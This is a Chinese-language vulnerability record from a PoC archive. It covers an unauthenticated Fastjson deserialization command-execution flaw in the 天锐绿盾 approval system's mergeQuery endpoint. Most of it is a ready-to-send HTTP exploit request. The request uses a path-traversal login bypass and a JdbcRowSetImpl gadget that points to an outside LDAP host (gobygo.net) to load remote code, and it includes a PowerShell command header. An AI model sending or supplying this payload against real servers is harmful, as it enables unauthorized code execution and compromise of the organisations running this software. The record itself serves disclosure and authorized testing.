---
title: 天锐绿盾审批系统 /trwfe/login.jsp/.%2e/rest/ext/mergeQuery 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#TIPPAY
biupoc_url: https://poc.biu.life/ti/WhGyKmNFIUhyl2xqWBEeJrxzKTzc0VRKKXQp9EML4UGR7Fha5Y2qwr_arSS35dNGl3WE6m6KV-wt4bd4W4WP-_V6tlZEQappMFs1BaFMvUa9aJMLzZZj7vtP_g0HJVf4PfMLNQPCK5-rPXuyt0E3kw
references:
- https://mrxn.net/jswz/trwfe-mergeQuery-rce.html
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
---

# 天锐绿盾审批系统 /trwfe/login.jsp/.%2e/rest/ext/mergeQuery 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WhGyKmNFIUhyl2xqWBEeJrxzKTzc0VRKKXQp9EML4UGR7Fha5Y2qwr_arSS35dNGl3WE6m6KV-wt4bd4W4WP-_V6tlZEQappMFs1BaFMvUa9aJMLzZZj7vtP_g0HJVf4PfMLNQPCK5-rPXuyt0E3kw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统的 /rest/ext/mergeQuery 接口存在 Fastjson 反序列化漏洞，该接口在处理用户提交的 JSON 数据时未进行有效的安全校验，攻击者可构造恶意 JSON 数据利用 Fastjson 反序列化缺陷，在未经授权的情况下触发服务器执行任意代码。

## PoC

```http
POST /trwfe/login.jsp/../rest/ext/mergeQuery HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 328
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.10 Safari/605.1.15
Connection: close
Cmd: powershell 
Accept-Encoding: gzip

[
    {
        "requestType": "trusteeMsg",
        "requestBody": {
            "userId": {
                "@type": "com.sun.rowset.JdbcRowSetImpl",
                "dataSourceName": "ldap://gobygo.net/A4",
                "autoCommit": true
            },
            "createTime": "2023-01-01"
        }
    }
]
```

独立文件：[`pocs/2026/2026_天锐绿盾审批系统-trwfe-login-jsp-2e-rest-ext-mergequery-命令执行漏洞.http`](../../pocs/2026/2026_天锐绿盾审批系统-trwfe-login-jsp-2e-rest-ext-mergequery-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#TIPPAY
- https://mrxn.net/jswz/trwfe-mergeQuery-rce.html
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
